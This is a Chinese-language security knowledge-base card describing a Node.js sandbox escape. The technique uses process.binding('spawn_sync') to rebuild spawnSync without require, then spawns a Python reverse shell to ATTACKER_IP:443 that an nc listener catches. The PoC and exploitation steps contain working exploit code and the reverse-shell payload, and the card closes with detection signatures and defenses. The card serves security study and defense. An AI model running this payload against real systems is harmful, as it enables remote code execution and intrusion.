---
id: binary-pwn-sandbox-escape-nodejs-process-binding-spawn-sync
title: 无 require 的 Node.js 沙箱里起子进程：process.binding('spawn_sync') 重实现 spawnSync，spawn python 反弹 shell
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: nodejs-process-binding-spawn-sync
tags:
- javascript
- nodejs
- vm
- sandbox-escape
- process-binding
- spawn-sync
- child-process
- reverse-shell
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T18:48:38+08:00'
  notes: 已对照原文核对：复用现成 no-require spawn_sync 适配代码，仅改 process.binding→this.process.binding、console.log→print，spawnSync("python", ["-c", ...socket 连接...]) 反弹 shell、攻击机 nc -nvlp 443 收到 whoami=user 与 ifconfig 输出，均与原文一致（原文载荷示例连 127.0.0.1:443，卡内 PoC 改为占位 ATTACKER_IP 合理）。dedup 复跑仅命中自身（trigram 1.0），related 均为不同链；与 fs 卡为同一前提下的两种不同能力，分卡合理并已互相链接。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-nodejs-process-binding-spawn-sync/
draft: false
kb_aliases:
- process.binding('spawn_sync')
- 无 require spawnSync
- Node.js 沙箱起子进程
- spawn_sync playground
- 沙箱内 spawn python 反弹 shell
- spawnSync 反射反弹 shell
---

## 一句话结论

当 Node.js 进程内沙箱禁用了 `require`/`child_process`、但 `this.process` 仍可达时，可用未文档化的 `process.binding('spawn_sync')`（配合 stdio/pipe 相关的内部绑定）重新拼出一个 `spawnSync` 适配层，直接 spawn 系统命令；原文复用现成的 no-require spawn_sync 适配代码（只把 `process.binding` 改成 `this.process.binding`、`console.log` 改成 `print`），执行 `spawnSync('python', ['-c', '...socket 连回...'])`，在攻击机 `nc -nvlp 443` 收到 sh 反弹 shell。

## 原理

- **`child_process.spawnSync` 底层就是 `process.binding('spawn_sync')`**：Node 的 JS 层 `spawnSync` 只是把命令、参数、环境变量和 stdio 配置打包后交给内部 C++ 绑定 `spawn_sync.spawn(...)` 去 fork/exec。沙箱删掉 `require` 和全局 `child_process` 并不影响这个绑定对象——只要 `process` 可达，就能直接拿它重新封装一个最小 `spawnSync(command, args)`。
- **适配层要做什么**：现成的 no-require spawn_sync playground（CapacitorSet 的 gist）就是把 `spawn_sync.spawn` 的参数结构（`file`/`args`/`envPairs`/`stdio` 等）与 stdout/stderr 收集封装成类似 `child_process.spawnSync` 的接口，全程纯 JS 不调用 `require`；放进目标沙箱时只需改两处全局引用：`process.binding(...)` → `this.process.binding(...)`、`console.log` → 沙箱提供的 `print`。
- **反弹 shell 载荷**：拿到 `spawnSync` 后执行 `spawnSync('python', ['-c', 'import socket,subprocess,os;s=socket.socket(...);s.connect((IP,443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'])`：python 建立到攻击者监听端口的 TCP 连接，把 fd 0/1/2 dup 到 socket，再起 `/bin/sh -i`，攻击机 `nc -nvlp 443` 就直接得到交互 shell；spawnSync 的 stdout/stderr 还可回显到 `print`。
- **为什么成立**：沙箱限制的是 JS 模块加载层（require/模块白名单），并没有切断 Node 进程自身的操作系统能力；进程内沙箱（vm/lodash.template 求值）不是安全边界，`process` 及其内部绑定一旦可达即可升级为子进程执行/RCE。
- **边界**：前提是 `this.process` 可达且 binding 未被删/未冻结；不同 Node 版本的 `spawn_sync` 选项字段与返回结构不同，需要用该版本可用的适配层或按源码调整；目标需有 python/perl/nc 等可执行解释器（原文用 python）；目标出网被阻断时反弹 shell 失败（可改用 `binding('fs')` 写 authorized_keys 等其他能力）。

## 触发条件

- 应用在进程内沙箱中执行用户可控 JS，上下文里 `this.process` 可访问（`require`/`child_process` 被禁用并不够）；
- `process.binding` 未被移除或代理，`binding('spawn_sync')` 能取到 C++ 绑定；
- 目标主机可出站连接攻击者监听端口（或存在可用的回连通道），并装有 python 等解释器；
- 有回显时可通过 spawnSync 的 stdout/stderr 确认执行结果。

## 利用步骤

1. 沙箱内侦察确认 `this.process` 与 `process.binding` 可用（`JSON.prune(this)` 见 process；`print(typeof this.process.binding)`）。
2. 准备 no-require spawnSync 适配层（现成 gist 或自写）：核心是 `var P = this.process; var spawn_sync = P.binding('spawn_sync');`，按其 `spawn` 选项结构组装 command/args/env/stdio 并收集输出；把 `process.binding` 一律换成 `this.process.binding`、`console.log` 换成 `print`。
3. 攻击机先监听：`nc -nvlp 443`。
4. 沙箱里执行 `spawnSync('python', ['-c', 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'])`。
5. 收到反弹 shell，`whoami`/`ifconfig` 验证后继续后续操作。

## PoC

```javascript
// 前置：在沙箱内已有基于 this.process.binding('spawn_sync') 的 spawnSync 适配层
// （原文复用现成 no-require spawn_sync playground，仅改 process.binding -> this.process.binding、console.log -> print）
// var P = this.process;
// var spawn_sync = P.binding('spawn_sync');   // 再按该 Node 版本的选项结构封装 spawnSync(cmd, args)

var resp = spawnSync('python', ['-c',
  'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);' +
  's.connect(("ATTACKER_IP",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);' +
  'os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
]);
print(resp.stdout);
print(resp.stderr);
```

```bash
# 攻击机
nc -nvlp 443
# 收到: Connection from [target] ... sh-4.2$ whoami -> user
```

## 变体与关联

- 关联：[[binary-pwn-sandbox-escape-nodejs-process-binding-fs-file-rw]]（同一前提 `this.process` 可达，用 `binding('fs')` 直接读写文件，`Error().stack` + `JSON.prune(this)` 侦察）。
- 关联：[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]（先经 `this.constructor.constructor` 拿宿主 process，再 `mainModule.require('child_process')`）、[[binary-pwn-sandbox-escape-safer-eval-clearimmediate-constructor-process]]（safer-eval 逃逸卡的变体一节也提到 `process.binding('spawn_sync')` 作为 `mainModule` 不可用时的替代路径）。
- 变体：`spawnSync` 的 stdout 有回显时可直接执行 `id`/`ls`/`cat` 拿结果；无回显时用 python/perl/bash `/dev/tcp` 反弹；也可用 `binding('tcp_wrap')`/`pipe_wrap` 等内部绑定自建 socket。
- 变体：不能出网但能写文件时，转用 `binding('fs')` 写 `~/.ssh/authorized_keys` 或写入 Web 可访问目录。
- 边界：Node 版本差异导致选项结构不匹配时适配层需调整；`spawn_sync` 被删/被代理、沙箱改用 isolated-vm、目标无 python 或出网受限时需换路径。

## 检测与防御

- **根本防御**：进程内 JS 沙箱不能作为安全边界；不可信代码改用 `isolated-vm` 或独立进程/容器 + seccomp/namespace + 只读挂载与网络策略。
- **收缩上下文**：不要把 `process`/宿主对象带进沙箱；去掉用户可控脚本/表达式功能；仅注入白名单纯数据。
- **检测**：脚本/表达式出现 `process.binding`、`spawn_sync`、`spawnSync`、`child_process`、`python -c`、`/bin/sh -i`、`Socket` 连接等特征；Node 进程派生 python/sh 子进程；容器内出站 443 等异常外连；沙箱接口返回 `uid=`、`sh-4.2$` 等命令输出。
- **运行权限**：Node 以低权限用户运行，限制可执行文件/出网与文件系统写权限，降低逃逸后影响。
